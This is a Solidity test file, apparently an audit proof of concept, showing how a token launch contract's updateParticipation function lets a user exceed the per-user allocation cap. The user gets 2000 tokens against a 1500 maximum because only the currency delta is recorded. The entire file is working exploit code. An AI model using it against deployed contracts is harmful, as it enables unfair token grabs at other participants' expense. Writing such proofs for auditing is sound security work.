// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.22;

import "./ExhibitHarness.sol";
import "../../src/Launch.sol";
import "../../src/Types.sol";
import "../Launch.Participate.t.sol";

contract Exploit_252_L11_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address attacker = user1;
        _attacker(attacker);

        bytes32 groupId = _createExploitGroup();
        bytes32 userId = bytes32("user1");
        bytes32 part1 = bytes32("part1");
        bytes32 part2 = bytes32("part2");

        _participate(attacker, groupId, part1, userId, 1000 * 10 ** launch.tokenDecimals());

        UpdateParticipationRequest memory req = UpdateParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: groupId,
            prevLaunchParticipationId: part1,
            newLaunchParticipationId: part2,
            userId: userId,
            userAddress: attacker,
            tokenAmount: 2000 * 10 ** launch.tokenDecimals(),
            currency: address(currency),
            requestExpiresAt: block.timestamp + 1 hours
        });

        bytes memory sig = _signRequest(abi.encode(req));
        bytes memory data = abi.encodeWithSelector(Launch.updateParticipation.selector, req, sig);

        vm.prank(attacker);
        bool ok = _bypass("exceed max user token allocation", address(launch), data);
        assertTrue(ok, "bypass failed");

        ParticipationInfo memory info = launch.getParticipationInfo(part2);
        uint256 recorded = launch.getUserTokensByLaunchGroup(groupId, userId);

        assertEq(info.tokenAmount, 2000 * 10 ** launch.tokenDecimals(), "tokenAmount not set");
        assertEq(recorded, 1500 * 10 ** launch.tokenDecimals(), "userTokens should be inflated by currency delta");
        assertGt(info.tokenAmount, 1500 * 10 ** launch.tokenDecimals(), "actual token amount should exceed max");
    }

    function _createExploitGroup() private returns (bytes32 groupId) {
        groupId = keccak256("exploitGroup");
        CurrencyConfig memory cfg = CurrencyConfig({tokenPriceBps: 5e17, isEnabled: true});
        LaunchGroupSettings memory settings = LaunchGroupSettings({
            finalizesAtParticipation: false,
            startsAt: block.timestamp,
            endsAt: block.timestamp + 1 days,
            maxTokenAllocation: 10000 * 10 ** launch.tokenDecimals(),
            minTokenAmountPerUser: 500 * 10 ** launch.tokenDecimals(),
            maxTokenAmountPerUser: 1500 * 10 ** launch.tokenDecimals(),
            status: LaunchGroupStatus.ACTIVE
        });

        vm.startPrank(manager);
        launch.createLaunchGroup(groupId, address(currency), cfg, settings);
        vm.stopPrank();
    }

    function _participate(address user, bytes32 groupId, bytes32 partId, bytes32 userId, uint256 tokenAmount)
        private
    {
        ParticipationRequest memory req = ParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: groupId,
            launchParticipationId: partId,
            userId: userId,
            userAddress: user,
            tokenAmount: tokenAmount,
            currency: address(currency),
            requestExpiresAt: block.timestamp + 1 hours
        });

        bytes memory sig = _signRequest(abi.encode(req));

        vm.startPrank(user);
        currency.approve(address(launch), type(uint256).max);
        launch.participate(req, sig);
        vm.stopPrank();
    }
}
